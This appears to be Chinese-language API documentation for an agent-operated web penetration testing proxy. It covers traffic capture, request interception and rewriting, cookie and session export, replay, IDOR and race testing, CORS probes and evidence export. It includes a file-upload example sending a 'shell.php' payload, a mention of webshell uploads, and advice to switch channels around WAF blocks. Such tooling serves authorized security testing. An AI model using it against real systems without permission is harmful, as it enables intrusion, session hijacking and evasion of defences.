| `browser.packetList` | `{"filter":"password 或正则 a|b","limit":50,"offset":0,"dedup":false,"tabId":"可选标签id"}` | `{count,packets[]}`（`dedup:true` 时额外附 `deduped:true,removed:<被去重条数>`，实测 2 条同 URL → `count:1,removed:1`），filter 按**正则**匹配域名/方法/状态码/origin/URL（`a|b` 交替=并集，忽略大小写；普通词=字面子串，单关键词结果与旧版一致；非法正则如未闭合 `[` 自动回退字面匹配）；（续见本节末尾条目） |
| `capture.filter.set` | `{"host":"","mime":"","minStatus":0,"maxStatus":999}` | 全局服务端过滤，只影响 `browser.packetList` 的返回，不影响抓包入册；`capture.filter.clear` / `capture.filter.status` 清理与查看 |
| `browser.packetDetail` | `{"id":3}` 或 `{"id":3,"bodyMaxLen":512,"headersMaxLen":512,"skipRequestBody":false,"tabId":"可选标签id"}` | 请求/响应头、请求体、响应体、状态码；（续见本节末尾条目） |
| `browser.replay` | `{"id":3,"url":"可改","method":"可改","useBrowserSession":true,"dryRun":false}` | `{ok,status,error,timeMs,responseBody,requestEcho,useBrowserSession}`； |
| `packet.search` | `{"keyword":"admin","scope":"both\|request\|response","filter":"可选 url 过滤","limit":200}` | 在已捕获请求/响应**正文**里全文检索，返回 `{count,results[]}`，每条含 `{id,method,url,status,where,snippet}`（命中上下文片段） |
| `packet.export` | `{"path":"C:/x/traffic.har","filter":"可选"}` | 把捕获流量（请求+响应全量，按 `filter` 过滤、省略则全部）导出为 **HAR 1.2** 文件，返回 `{ok,path,count}`；输出恒为 HAR（`format` 参数不存在） |
| `packet.import` | `{"path":"C:/x/traffic.har"}` | 从 HAR 文件导入流量到当前捕获列表，返回 `{ok,imported}` |
| `packet.diff` | `{"id1":1,"id2":2,"side":"response\|request"}` 或 `{"text1":"...","text2":"..."}` | 行级 Diff（LCS），返回 `{ok,side,addedCount,removedCount,unchangedCount,added[],removed[]}`，用于基线响应 vs 注入后响应对比（盲注/半盲注） |

### 上表方法说明（长文，按需阅读）

- `browser.packetList` —— 传 filter 时响应附 `filterMode:"regex|literal"`，`count=0` 附 `hint`（含 count 与 mode，不静默空结果）；filter 命中时每条附 `matchedIn:"url\|domain\|method\|status\|origin"`（未传 filter 不带该字段）；每条附 `origin:"browser|repeater"`（P2）；
  `limit`（显式传入才分页，clamp 1..500）与 `offset`（clamp 0..100000）规格化分页，**从最新往回翻**（offset=0→最新 limit 条）；**不传 limit = 旧行为**（最多 200 条，最新优先）；**`afterId`（可选）：只返回 id 大于该值的增量新包**（配合 keepalive 监督/长驻轮询只拉增量，不传=全量旧行为；传入时响应附 `afterId` 回显，count=0 为空结果非错误）；
  `tabId` 只看该标签独立捕获（不传=激活标签）。**证据指纹**：每条 packet 附 `reqId`（=id，与 `req#N` 一一对应）、`reqHash`（**请求**原文 SHA-256 全 64 hex=`METHOD+\n+URL(含query)+\n+body`，同 path 不同 query/body 必不同，P4）、`respSha256`（**响应**体 SHA-256，名实相符）、`reqSha256`（=respSha256 同值，兼容保留，**已 deprecated：实为响应体哈希，
  区分请求请用 reqHash**——首次 packetList 响应 `hint` 提示一次）、`fpLine`（单行证据文本，sha 段= `reqhash:<reqHash前16>`，可直接进 `verify_ledger.py` E4 指纹行）
- `browser.packetDetail` —— **证据与重定向链**：返回附 `reqId`/`reqHash`/`respSha256`/`reqSha256`（deprecated，=respSha256）/`fpLine`/`origin`（repeater 包同样可查，requestHeaders=实际发出的全量头），3xx 链附 `redirectChain:[{requestLine,status,location,isCrossHost}]`（非重定向为 null）与 `isRedirectHop`；
  **PII 打码**：requestBody/responseBody 经 `agent.setRedaction` 默认 PII 打码；`bodyMaxLen` **per-call 优先**——显式传值即截到该长度（`0`=取全），省略才用 N1 全局 `maxBodyLen`（默认 512，见 §O1/P1-1）；**N1 开启时头值另按 `maxHeadersLen`（默认 512）兜底截断，与显式 `headersMaxLen` 取较小值**（economy 关闭=头全量原状）；`tabId` 指定该标签的包

## 证据指纹与 evidence.export（E4 台账）

> 每个数据包自带可直接进 sec-workflow `verify_ledger.py` E4 的指纹（`req#N` / `reqhash:` / `curl `），改包/重放/导航证据不再靠人工拼字符串——杜绝"假指纹闭环"。指纹按**请求原文哈希**（`reqHash`）区分探针：同形响应/空响应体也能一一对应（2026-10 P4）。

| 方法 | params | 说明 |
|---|---|---|
| `evidence.export` | `{"format":"fp\|curl\|json","tabId":"可选标签id","since":N,"sessionId":"会话名"}` | fp=证据行数组（`curl "URL" → 200 req#N reqhash:hex16`，直接过 E4）；`format:"curl"`=可复制 curl 命令行（全量请求头含 Cookie、`--data-binary` 体），可与浏览器拿到同一 status 复核；（续见本节末尾条目） |
| `evidence.report` | `{"format":"markdown\|html\|json\|sarif","afterId":0,"limit":500,"sessionId":"可选","minSeverity":"info","title":"报告标题","path":"可选落盘路径"}` | 把 `scan.passive` 线索与证据台账合成报告；`sarif` 输出 SARIF 2.1.0 JSON；返回 `{ok,format,title,packetCount,findingCount,chars,writtenTo,warn,report,hint}` |
| `agent.schedule.add` | `{"method":"scan.passive","params":{},"delayMs":1000,"intervalMs":60000,"cron":"0 2 * * *","name":"可选"}` | 延时/周期执行本机 RPC；`intervalMs:0` 一次性；`cron` 为 5 段（分 时 日 月 周），命中时执行 |
| `agent.schedule.list` | `{}` | 查看任务运行状态与最近结果 |
| `agent.schedule.cancel` | `{"id":N}` | 取消单个调度任务 |
| `agent.schedule.clear` | `{}` | 取消全部调度任务 |

- 证据链五件套：`browser.packetList`/`browser.packetDetail` 每条附 `reqId`（`req#N` 一一对应）、`reqHash`（请求原文哈希，区分探针）、`respSha256`（响应体哈希）、`reqSha256`（deprecated 兼容）、`fpLine`；`repeater.send` 主动探针同样返回全套并入册（`origin:"repeater"`，P2）；`agent.status.evidenceCount` 供后台核数；`evidence.export` 把整会话导出成可粘贴的指纹/curl 行。
- **合规打码**：`evidence.export` curl 行体、`packetDetail` 双 body、`repeater.send.responseBody` 默认走 `agent.setRedaction`（手机/身份证/邮箱/银行卡 + 自定义 patterns，partial=保留前3后4）。
> **已实装（2026-10-13，P0 #20）**：`evidence.export` 支持 `format:"json"`，产出 `{items:[{reqId,reqHash,respSha256,fpLine}]}` 直接喂 `sec-workflow/scripts/evidence_recheck.py` 的通用 JSON 消费者（实测：27 条 req# 解析通过、exit 0；`format:"fp"`/`"curl"` 回归不破）。条目仅含 id/哈希/fpLine（体不入条目），`piiRedacted` 恒 0。

> **条目字段（2026-10-24 复核）**：`format:"json"` 的每个 item 现含 `reqId / method / session / reqHash / respSha256 / status / fpLine / failed`。`method` 是明文方法（E19 用它硬核对 `reqHash = SHA256(METHOD+\n+URL+\n+body)`），`session` 供跨轮追溯；`respSha256` 在失败探针（status=0 或 HasError）上为 `null`，不要再按「空体统一哈希」理解。`status` 是明文状态码：`failed` 只回答「采到没采到」，**502/503/504 这类代理或网关的错误页采到了但并不是目标响应**，跨主机比 `respSha256` 前必须先用 `status` 分层（2xx 才是目标应答）。

> **`path` 真落盘（2026-10-24 复核）**：传 `path` 会把 `{"ok":true,"count":N,"items":[...]}` **写到该文件**（UTF-8 BOM），返回 `writtenTo`；目标不可写时返回 `writtenTo:null` + `warn`（**不静默 ok**）。仍然**建议**调用方从返回值取 `items` 再自行 `json.dump`——那是**防御性冗余**（依赖进程对目标路径可写），不再是「`path` 无效、必须自己落盘」。

> **现状坑（第十轮实测 · known-issues #54/#55/#56）—— 采集纪律**：
> ① **`path` 参数不落盘**：`evidence.export` 传 `path`（相对/绝对都试过）返回 `{"ok":true,"count":N,"items":[…]}` 但**磁盘零文件**。所以**不要相信返回值里的落盘语义**——证据必须**从响应体 `items` 自行 `json.dump` 落盘**。
> ② **实例随启动命令结束约 1 分钟内静默死亡**（`breakaway=False` 未脱离父作业对象，日志无错、无 crash dump）。故须把 **「启动 agent → 采集 → `evidence.export` → 自行落盘」塞进同一条命令**内串行执行，否则丢包（实测曾丢失 `req#1–41`）。
> ③ **`req#` 跨实例复用**（同号在不同运行指向不同请求）→ 取证一律用**返回值里的 `reqId`**，禁止硬编码；采集后立即导出并冻结，台账只在**同一导出文件内**引用。`fpLine` 的 sha 段是**请求**哈希（`reqHash`），响应哈希须取 `respSha256` 字段（D2 双基准：命中 reqHash 或 respSha256 任一即通过）。
> ④ **一个实例只服务一个目标**：导出是**整会话**的，同一实例先跑本地靶场再切客户目标时，靶场请求会留在导出里并占住前面的 `req#`——本轮所有锚点随之后移（台账的「可追溯」会追到别人的请求上），登录态也可能串。**换目标前重开实例**（或清空会话再采）；`sec-workflow` 的 S37 会按 host 判出这类混入。

### 上表方法说明（长文，按需阅读）

- `evidence.export` —— `format:"json"`=结构化证据对象 `{items:[{reqId,method,session,reqHash,respSha256,status,fpLine,failed}]}`（`method`=明文方法，供 E19 硬核对 `reqHash`；`session`=会话追溯；
  `respSha256` 在失败包 status=0/HasError 时为 **null**，不再是 sha256("") 的假值）（`failed:true`=探针失败 status=0/HasError，2026-10-14 P0-3），直接喂 `sec-workflow/scripts/evidence_recheck.py --evidence`（2026-10-13 实装，items 条目仅含 id/哈希/fpLine/failed，piiRedacted 恒 0，URL 不打码口径与 curl 分支一致）；`since`=只导出 id>since 的包；
  `sessionId`=只导出该会话戳的包（需先 `agent.setSession`，P2-d 防多台账串轮）；`path`=**真落盘**该 JSON（UTF-8 BOM），成功回 `writtenTo`，失败回 `writtenTo:null`+`warn`；fp/curl 返回 `{ok,format,count,evidenceCount,piiRedacted,hint,lines[]}`，json 返回 `{ok,format,count,evidenceCount,piiRedacted,hint,items[]}`。**PII 打码**：curl 行内体默认经 PII 打码（`piiRedacted`=打码条数），
  `agent.setRedaction pii:false` 时 `hint` 给合规注意

## 拦截与改包

| 方法 | params | 说明 |
|---|---|---|
| `packet.intercept.setEnabled` | `{"enabled":true,"tabId":1,"taskId":"可选"}` | 开启拦截。**`tabId` 为数字**：传则只开该标签的 per-tab 通道（仅拦该标签请求）；不传=全局通道（拦所有标签）。`taskId` 绑定到任务（见下文多任务并发）； |
| `packet.intercept.list` | `{"tabId":1}` | `{enabled,items[]}`；items 含 id/method/url/state/tabId。**`tabId` 数字**：传则只查该标签 per-tab 桶；不传/`null`=全局桶。per-tab 桶与全局桶相互隔离（实测：per-tab 模式下全局桶为空） |
| `packet.intercept.forward` | `{"id":1,"tabId":1,"taskId":"可选","url":"可改","method":"可改","headers":[{"name":"X","value":"Y"}],"body":"可改"}` | 放行；改 URL/方法/头/体同前。**归属校验**：`tabId`/`taskId` 须与被挂起请求所属通道一致，否则 `error:NOT_OWNER` |
| `packet.intercept.drop` | `{"id":1,"tabId":1,"taskId":"可选"}` | 丢弃。**归属校验**同 forward |
| `packet.intercept.setBreakpoints` | `{"tabId":1,"rules":[{"urlContains":"login","method":null,"headerContains":null,"bodyContains":null}]}` | 设置条件断点，返回 `{ok,count,tabId,registered,applied,effectScope}`：`registered=true` 仅表示规则已注册；`applied=true` 需已实际命中挂起（跟进看 `listBreakpoints` 的 `hits`）；`rules` 非数组回 `warn:rules_unparsed`；（续见本节末尾条目） |
| `packet.intercept.listBreakpoints` | `{"tabId":1}` | `{rules[]}`；`tabId` 数字：传则查该标签规则，不传=全局规则 |
| `packet.intercept.get` | `{"id":1,"tabId":1}` | 读取被挂起请求的 `method/url/headers/body/state`；`tabId` 数字：指定所属通道（不传默认全局桶） |

> **多任务并发**：每个标签的请求拦截按 `tabId` 走独立 per-tab 通道，未指定 tabId 的调用走全局通道兜底；per-tab 桶与全局桶隔离、互不可见。两个 Agent 可分别 `setEnabled {tabId:A}` / `setEnabled {tabId:B}` 同时拦截各自标签的请求而互不干扰。关 per-tab 再 `setEnabled {}` 干净回退全局（无状态污染）。`forward`/`drop` 带 `tabId`/`taskId` 做归属校验，防止误动他人挂起项。详见下文「多任务并发」与 `task.*`。

### 上表方法说明（长文，按需阅读）

- `packet.intercept.setBreakpoints` —— `effectScope=new_requests_only`（**断点/拦截只对注册后新发起的请求生效，已加载页面的 XHR 用 `setEnabled {replayExisting:true}`**）；**需先 `packet.intercept.setEnabled {"enabled":true}` 才会真正挂起**；`tabId` 数字：规则只作用于该标签通道（per-tab 隔离），不传=全局规则

## 多任务并发（task.*）

> 让多个 Agent / 任务同时使用不同标签抓包改包，互不串 Cookie 与拦截状态。每个标签是独立浏览器上下文（Cookie/存储隔离），用**数字** `id` 寻址（来自 `browser.listTabs`）。

| 方法 | params | 说明 |
|---|---|---|
| `task.begin` | `{"name":"可选","tabId":1,"agentId":"可选"}` | 把任务绑定到某标签，返回 `{ok,taskId,tabId,name,projectId}`（taskId 形如 `t2`）；带 `agentId` 且该 agent 有当前项目时任务打戳归属；标签已归属他人项目 → `PROJECT_NOT_OWNER` |
| `task.list` | `{}` 或 `{"agentId":"..."}` 或 `{"projectId":"..."}` | 返回 `{tasks[]}`，每项 `{taskId,tabId,name,stale,url,interceptEnabled,heldCount,projectId}`；带过滤时只回本项目任务（未打戳任务不出现在过滤结果） |
| `task.end` | `{"taskId":"t2","agentId":"可选"}` | 结束任务并清理其通道/挂起项，返回 `{ok,cleaned}`；结束他人项目任务 → `PROJECT_NOT_OWNER` |

## 项目硬隔离 Project（2026-10-13）

> 多 Agent 并发的隔离单元。每个 agent 用**自己的 `agentId` 参数**声明身份（HTTP 无连接态，agentId 即身份），在项目内创建的标签/任务/会话自动打 `projectId` 戳；带 `agentId` 的调用操作他人项目资源 → `PROJECT_NOT_OWNER`。不带 `agentId` = 旧单 Agent 语义，完全向后兼容。

| 方法 | params | 说明 |
|---|---|---|
| `project.create` | `{"projectId":"proj-a-src","agentId":"alice"}` | 创建项目（projectId 全局唯一 ≤64），返回 `{ok,projectId,ownerAgentId,createdAt}`；创建后该 agent 的 current 项目即指向新项目，后续 `newTab/task.begin/session.save` 自动打戳 |
| `project.use` | `{"projectId":"...","agentId":"..."}` | 切换当前项目；非 owner → `PROJECT_NOT_OWNER`；不存在 → `PROJECT_NOT_FOUND` |
| `project.list` | `{}` 或 `{"agentId":"..."}` | 每项 `{projectId,ownerAgentId,tabCount,taskCount,sessionCount,current}` |
| `project.info` | `{"projectId":"..."}` | `{ownerAgentId,createdAt,tabIds[],taskIds[],sessionNames[]}` |
| `project.close` | `{"projectId":"...","agentId":"...","closeTabs":true}` | owner 关闭项目：关项目内全部标签 + 结束全部任务 + 摘除归属索引；返回 `{closedTabIds,endedTaskIds}`；非 owner → `PROJECT_NOT_OWNER` |

> 受归属校验覆盖的操作（2026-10-13 收口为**中央预分发校验**）：凡带 `agentId` 且显式携带 `tabId`/`taskId` 的调用——navigate/click/fill/eval/getDom/screenshot 等全部 browser.*，packet.intercept.*，task.*，session.load——在分发前统一查归属，越界 `PROJECT_NOT_OWNER`（agent.* 控制面豁免）；`closeTab/closeTabs/task.end/session.load` 另有动作内联双保险；`listTabs/task.list` 带 `agentId`/`projectId` 时只回本项目资源。**未打戳资源不受校验**（隔离是 opt-in 增强，单 Agent 流程零破坏）。

> 匹配替换（Match & Replace）在请求**发出前**改写 URL/请求头/请求体；断点在匹配时把请求挂起到拦截列表，二者可叠加使用。

## 匹配替换 Match & Replace

| 方法 | params | 说明 |
|---|---|---|
| `match.replace.setEnabled` | `{"enabled":true}` | 启用/停用整组规则 |
| `match.replace.list` | `{}` 或 `{"tabId":1}` | `{enabled,tabId,rules[]}`；rule 含 id/enabled/scope/Target/find/replace/isRegex/caseSensitive/**`appliedCount`（近 60 秒实际命中并改写次数，未命中显式 0）与 `applied`（是否命中过）**——规则加完"到底生效没有"看这里 |
| `match.replace.add` | `{"enabled":true,"scope":"request"\|"response","target":"url"\|"header"\|"body","find":"...","replace":"...","isRegex":false,"caseSensitive":false,"tabId":"可选","taskId":"可选"}` | 新增规则，返回 `{ok,id,tabId,registered,applied}`：`registered=true` 仅表示已注册，**`applied` 当场恒为 false**（规则要等下一次真实请求经过才可能命中，实际命中次数用 `match.replace.list` 的 `appliedCount` 跟进）；scope=response 时改写响应头/响应体（response 仅支持 header/body target） |
| `match.replace.remove` | `{"id":N}` | 删除指定规则 |
| `match.replace.clear` | `{}` | 清空全部规则 |

> `find`/`replace` 为字符串：非正则时做字面替换；`isRegex:true` 时按正则替换（默认 IgnoreCase，caseSensitive:true 转大小写敏感）。`response` scope 的 body 改写同样作用于响应体。

## Cookie 与 Web 存储

| 方法 | params | 说明 |
|---|---|---|
| `cookie.list` | `{"domain":"可选子串过滤","includeValue":false,"tabId":"可选标签id"}` | `{count,cookies[]}`；cookie 含 domain/name/value/path/secure/httpOnly/expires/sameSite；**N1 开启且 `stripCookieValues`（默认 true）时 `value` 回占位 `"<len:N>"`（不回真值），要真值显式 `{"includeValue":true}`；N1 关闭或 `stripCookieValues:false` 回全量**；`tabId` 看该标签 jar（不传=激活标签） |
| `cookie.set` | `{"domain":"...","name":"...","value":"...","path":"/","secure":false,"httpOnly":false,"expires":"可选 ISO 时间"}` | 写入 Cookie（自动补 `https://` 前缀） |
| `cookie.delete` | `{"domain":"...","name":"可选"}` | 删除；不传 name 则删除该 domain 下全部 Cookie |
| `cookie.import` | `{"cookies":[{"domain":"...","name":"...","value":"...","path":"/","secure":false,"httpOnly":false,"expires":"可选"}]}` | 批量写入，返回 `{ok,imported}` |
| `storage.list` | `{"type":"local"\|"session","prefix":"可选","tabId":"可选标签id"}` | 列出 localStorage/sessionStorage 键值对；`tabId` 看该标签存储（不传=激活标签） |
| `storage.get` | `{"type":"...","key":"..."}` | 取单键 |
| `storage.set` | `{"type":"...","key":"...","value":"..."}` | 写单键 |
| `storage.remove` | `{"type":"...","key":"..."}` | 删单键 |
| `storage.clear` | `{"type":"..."}` | 清空该存储 |

> 所有 Cookie/存储操作作用于**当前激活标签**的页面上下文。

## 会话导出/导入/CSRF

| 方法 | params | 说明 |
|---|---|---|
| `session.export` | `{"tabId":"可选标签id"}` | 导出当前（或 `tabId` 指定）页面全部 Cookie + localStorage + sessionStorage：`{cookies[],storage:{local,session}}`（catalog 另登记的 `path` 参数实现未消费——只回 JSON 不落盘，known-issues #48） |
| `session.import` | `{"cookies":[...],"storage":{"local":{...},"session":{...}}}` | 把导出的会话注入当前页（Cookie 写入、存储按 setItem）；只吃**内联**入参（catalog 的 `path` 参数无效、缺文件静默返回 ok:true，known-issues #48；命名会话用 `session.save`/`session.load`） |
| `session.csrf` | `{}` | 在当前页扫描 CSRF/Token：meta[name*=csrf/token]、input[name*=csrf/token]、localStorage/sessionStorage 键含 csrf/token，返回 `{tokens[]}` |
| `session.save` | `{"name":"A"}` | 把**当前页面会话**（Cookie+存储）存入命名仓库（内存），返回 `{ok,name,cookies,savedAt}`——**`cookies`=已保存的 cookie 数量（int），非 cookie 列表**。做 IDOR A/B 对比时：账号 A 登录后 `save A`，账号 B 登录后 `save B`，免手工拷贝 Cookie |
| `session.load` | `{"name":"A"}` | 把命名仓库里的会话注入当前页（同 `session.import`），返回 `{ok,name,result}` |
| `session.list` | `{}` | `{sessions:[名字列表]}` |
| `session.remove` | `{"name":"A"}` | 删除命名会话，返回 `{ok,removed}` |

> 命名会话仓库配合 `idr.compare`：分别 `session.save A` / `session.save B` → `session.load A` 后用 `cookie.import`/拦截拿到 A 的请求 → `session.load B` 拿 B 的请求 → `idr.compare` 对比两账号响应差异。

## 重放器

| 方法 | params | 说明 |
|---|---|---|
| `repeater.add` | `{"url":"...","method":"POST","headers":[{"name":"Content-Type","value":"application/json"}],"body":"..."}` | 加入重放器（保留） |
| `repeater.send` | 同上 + `{"delayMs":200}` + `{"corsProbe":true,"corsOrigin":"可选"}` + `{"headers":{...对象式...}|[{name,value}],"useBrowserSession":true,"referer":"可覆盖","origin":"可覆盖","includeBody":true,"bodyMaxLen":N,"followRedirects":true,"maxRedirects":5}` + 见下 | 立即发送（可加 `delayMs` 请求间延时用于限流）；`followRedirects` 跟随 3xx，跨 host 丢 Cookie，返回增 `redirects`/`finalUrl`。返回 `{ok,status,error,timeMs,responseBody,setCookies,truncated,matched,hits,appliedDelayMs,probedWindowSec,requestEcho,warn,headersType,reqId,reqSha256,fpLine,cors?}`——**P2**：`reqId`/`reqSha256`（响应体 SHA-256 全 64 hex；（续见本节末尾条目） |
| `repeater.sendInPage` | `{"url":"...或同源相对路径","method":"GET","headers":{...}|[...],"body":"...","includeBody":true,"bodyMaxLen":N}` | **页内 fetch 重放**：CDP 在当前页上下文执行 `fetch(url,{credentials:'include'})`——自带浏览器指纹/Cookie/Referer/Origin，**`/` 开头相对路径自动补当前页 origin（不补 scheme）**。返回 `{ok,status,httpOk,finalUrl,responseBody,truncated,timeMs,error,code,hint}`；（续见本节末尾条目） |
| `repeater.abTest` | `{"url":"...","aSession":"alice","bSession":"bob","method":"GET","headers":{...可选公共头...},"body":"可选"}` | **双账号 A/B 对比（P11，BOLA/IDOR/越权一键取证）**：A、B 各用 `aSession`/`bSession`（`session.save` 命名会话）的 cookie 发同一请求——命名会话隔离不碰全局 jar、A/B 互不串；两份响应各自入册 packetList（`origin:"repeater"`，P2 同款 `respSha256`/`fpLine`）；（续见本节末尾条目） |
| `repeater.race` | 同上 + `{"count":5}` | 并发发送同一请求 `count` 次（默认 5，上限 200）用于**竞态条件**测试（并发领券、余额多扣/IDOR 并发），返回 `{ok,sent,results[]}`，每条含 `{status,error,timeMs,body,bodyOmitted,bodyMaxLenEffective,bodyTruncatedBy}`——**三态在每条上，不在顶层**（同一批并发响应长短不一，顶层单一值会误导） |
| `repeater.list` | `{}` | `{items[]}`，items 含 id/method/url/display |

> **`files`/`fields`（文件上传 PoC）**：`repeater.send` 支持结构化 multipart，无需手写 boundary：
> ```json
> { "url":"http://t/upload", "method":"POST",
>   "files":[{"name":"upload","fileName":"shell.php","contentType":"application/x-php","content":"<?php phpinfo();?>","encoding":"utf8"}],
>   "fields":[{"name":"token","value":"csrf"}] }
> ```
> `content` 可走 `encoding:"base64"` 传二进制（webshell/图片）。也可以直接传 `body` 字符串 + `headers:[{name:"Content-Type",value:"multipart/form-data; boundary=xxx"}]`，原文 `body` **逐字节透传**（不再被静默清空）。
> **内置 Cookie jar（对标 curl -b/-c）**：`repeater.send` 默认自动管理 Cookie——响应里的 `Set-Cookie` 会被存入该 host 的 jar，后续同 host 请求**自动带上**；返回里 `setCookies` 暴露每次的 `Set-Cookie`，便于显式提取/重挂。需要显式指定时用 `cookie` 字段或 `headers` 里的 `Cookie`（显式 Cookie 优先，不走 jar）。`idr.matrix`/`session.load` 注入的 Cookie 也走此通道。

> **登录态测试标准姿势**：重放登录态请求最常踩"丢 Cookie → 302 登录页 → 白忙一场"，两条重放链路都支持套用浏览器真实会话：
> 1. `browser.packetList {"filter":"..."}` 定位目标包 → `browser.packetDetail {"id":N}` 拿真实 URL/方法/请求头（**重放前必看**，query、表单按钮参数照抄）；
> 2. 二选一重放：**a)** `browser.replay {"id":N}`——默认 `useBrowserSession:true` 自动套用浏览器 Cookie/UA 保登录上下文，拿不准先 `{"id":N,"dryRun":true}` 预演（只回 `requestEcho`，**零发包**，可与 dryRun 前后包数对比验证）；**b)** `repeater.send {...}`——自建请求要登录态时**必须显式传 `useBrowserSession:true`**（默认 false），headers 对象式/数组式均可；
> 3. 排障：回 `warn=headers_unparsed`（`headersType=object|array|invalid`）→ 头一个都没解析出来，改格式后**以返回里的 `requestEcho` 为准确认头是否真发出**；重放结果是 302/登录页 → `useBrowserSession` 没开，或浏览器 jar 里该 Cookie 已过期（`cookie.list` 查）；403/401 疑似缺头 → 看 `requestEcho`（实际发出的头摘要），不要凭猜测加头。

> URL 的 query 会完整发送，不丢参数。表单类页面（如 pikachu 反射型 XSS）只有带提交按钮参数（`&submit=submit`）才处理/回显——浏览器表单提交自动带按钮参数，重放需在 URL 里补上。建议重放前先 `browser.packetDetail` 看真实请求完整 URL。

> **CORS 一跳判定（`corsProbe`）**：`repeater.send {"url":"https://t/api","method":"GET","corsProbe":true,"includeBody":false}` 一次 RPC 出 CORS 结论，不再 navigate→packetList→定位→packetDetail 四跳。**判定结果嵌套在返回体 `cors` 对象内**（`cors.verdict`/`cors.exploitability`/`cors.note`，返回形状见上表 `cors?`）——**顶层无 `verdict` 键**，按顶层键读取得 null，勿误判为探测未生效。`verdict` 判定口径（**P7 扩至 8 值，原 6 值语义不变**）：`NO_RESPONSE`（连接失败/无响应）→ `CLEAN`（无 ACAO）→ `REFLECT_ACAC`（ACAO==请求 Origin 且 ACAC:true，**可利用**）→ `REFLECT_NO_CREDENTIALS`（ACAO 反射探测 Origin 但无 ACAC，凭据跨域读被浏览器挡，**不可利用**）→ `CREDENTIALS_WITH_WILDCARD`（ACAO:* 且 ACAC:true，非标准组合、浏览器挡凭据通配，**需人工复核**）→ `WILDCARD_ACAC`（ACAO:* 无 ACAC，**可利用**读非凭据响应）→ `ACAC_ONLY`（仅 ACAC:true、ACAO 固定非请求 Origin）→ `WHITELIST_OK`（固定白名单）。返回 cors 对象增 `exploitability:"exploitable\|not_exploitable\|needs_review"` 与 `note`（一句话结论）；四个头（acao/acac/location/contentType）**恒全量返回**，不受 N1 `maxHeadersLen` 头截断影响；与 `includeBody:false` 正交组合。兼容：不传 `corsProbe` 返回体不变（无 `cors` 字段）。

### 上表方法说明（长文，按需阅读）

- `repeater.send` —— **跨轮响应漂移比对取此字段或 packetDetail，fpLine 的 sha 段不含它**）/`fpLine`（实测格式 `curl "<url>" → <status> req#N reqhash:<reqHash前16>`——P4 统一后 sha 段为**请求**哈希，与 packetList 同格式，可直接粘台账且被 `verify_ledger.py` E4 接受；
  响应哈希请用 `respSha256` 字段），且请求**入册 packetList**（`origin:"repeater"`，`packetDetail {id:reqId}` 可取回完整 requestHeaders 与 responseBody，filter 可按 origin 过滤；corsProbe/useBrowserSession 行为不变）；
  `headers` 支持对象式 `{"K":"V"}`/`{"K":["a","b"]}`（数组值=同名多值）与数组式 `[{name,value}]` 两种格式，解析出 0 个头返回 `warn:"headers_unparsed"`+`headersType:object\|array\|invalid`（绝不静默丢弃）；`useBrowserSession:true` 套用浏览器真实 Cookie/UA（按域名合并同名补缺，默认 false 保持旧独立 HttpClient 行为），`referer`/`origin` 可显式覆盖；
  返回体追加 `requestEcho`（实际发出的 method/url/headers 摘要，头值按 N1 `maxHeadersLen` 截断）——发回"缺 X 头"时先看 `requestEcho` 确认头是否真的发出**；返回增 `httpOk`（仅 2xx/3xx 为 true——`ok:true` 只代表请求完成，不代表拿到正常业务响应）与 `hint`（403/429/503→边缘 WAF/防护拦截提示，指引改用 `repeater.sendInPage` 换通道）**；
  **阻断分类**：`status>=400` 时返回增 `blockClass:"waf\|app\|ratelimit\|unknown"`（waf=CF/Akamai/Sucuri 等 WAF 头或 JS challenge body；app=应用层/越权 403 等业务拒绝；ratelimit=429/503/Retry-After），`hint` 随类分家——**app 提示"属漏洞证据、勿绕过，改为取证或换账号对比"（越权 403 不再被统一 WAF 话术误导）**，waf 提示 sendInPage 换通道，ratelimit 提示退避；`httpOk` 口径不变；
  **限流退避**：`agent.setThrottle enabled` 时遇 429/503/Retry-After 自动退避重试（≤3 次），返回增 `throttled/retries/waitedMs`；**PII 打码**：`responseBody` 默认经 PII 打码；**响应体编码（2026-10-14 已实装 P1-2）**：返回体增 `bodyEncoding:"text"|"base64"` 显式字段（packetDetail 同口径）；
  Content-Type 命中 `text`/`json`/`xml`/`javascript`/`ecmascript` 子串时返 UTF-8 文本（`application/javascript` 等 JS MIME 不再落 base64），否则返 base64，需调用方本地解码（PowerShell `[Text.Encoding]::UTF8.GetString([Convert]::FromBase64String(...))` / Python `base64.b64decode`）；
  二进制修复项：IsTextual 词表补 `javascript`/`ecmascript`，且返回体加 `bodyEncoding:"text|base64"` 免猜；**P6 诊断**：失败/异常态（`!ok` 或 `status>=400` 或 `warn=headers_unparsed`）返回增 `diagnostics:{cookieInjected,cookieSourceTabId,domainMatched,uaFromSession,authHeaderPresent,verdict}`——`verdict` 判定顺序 `PARAM_FORMAT`（头格式错 0 头）→`AUTH_HEADER_OK`（请求头含 
  Authorization/token 类头，Cookie 不算）→`MISSING_COOKIE`（useBrowserSession 且域不匹配/jar 空）→`EDGE_COOKIE_MISSING`（注入了 Cookie 仍 401）→`UNKNOWN`；**成功 200+ok:true 响应不含该键**（diagnostics 仅失败态出现），cookieSourceTabId 恒 null（cookie store 不携带来源标签）；
  **P10 解析快照**：`resolveSnapshot:true` 时返回**平铺**附加 `resolvedHeaders:[{name,source,fromEdge?}]`/`resolvedCookies:[{name,source,fromEdge}]`（`source` ∈ `explicit`（调用方显式传）/`session`（useBrowserSession 浏览器会话注入）/`jar`（内置 jar 自动带）；
  `fromEdge`=父域 cookie 注入），失败态 `diagnostics` 增 `edgeCookieCount`（父域注入数）/`jarCookieCount`（jar 按 host 命中总数——区分"根本没 jar"与"jar 有但域名不匹配"）/`jarDomains`（命中的 jar 域名列表，指明缺失 cookie 的域名来源）；默认不传该键返回体不变（只增不改）；`browser.replay {id,dryRun:true}` 响应**始终**附完整 `resolvedHeaders`/`resolvedCookies`（零发包预演）
- `repeater.sendInPage` —— 403/429/503→`httpOk:false`+hint（提示与 `repeater.send` 直连结果对比定位拦截点）；fetch 抛错（跨域 CORS/网络/证书，如 `TypeError: Failed to fetch`）→`ok:false`+`error`+hint（指引改用 `repeater.send` 直连，或在同源页内执行）；通道不可用→`code`+hint。与 `repeater.send` 直连互补：一个走浏览器上下文、一个走独立 HttpClient
- `repeater.abTest` —— 返回 `{ok,a:{status,respSha256,fpLine,respSample,diagnostics},b:{...},diff:{statusSame,bodySame,keyFieldDiffs}}`——`keyFieldDiffs` 含 `status:<a>vs<b>`/`json:<key>`（双 JSON 顶层键值不同）/`bodyLength:<a>vs<b>`；`respSample` 截 200 字符 + PII 打码；失败态每侧各带 P6 `diagnostics`（`cookieInjected`=会话注入数，含 P10 jar 统计）；
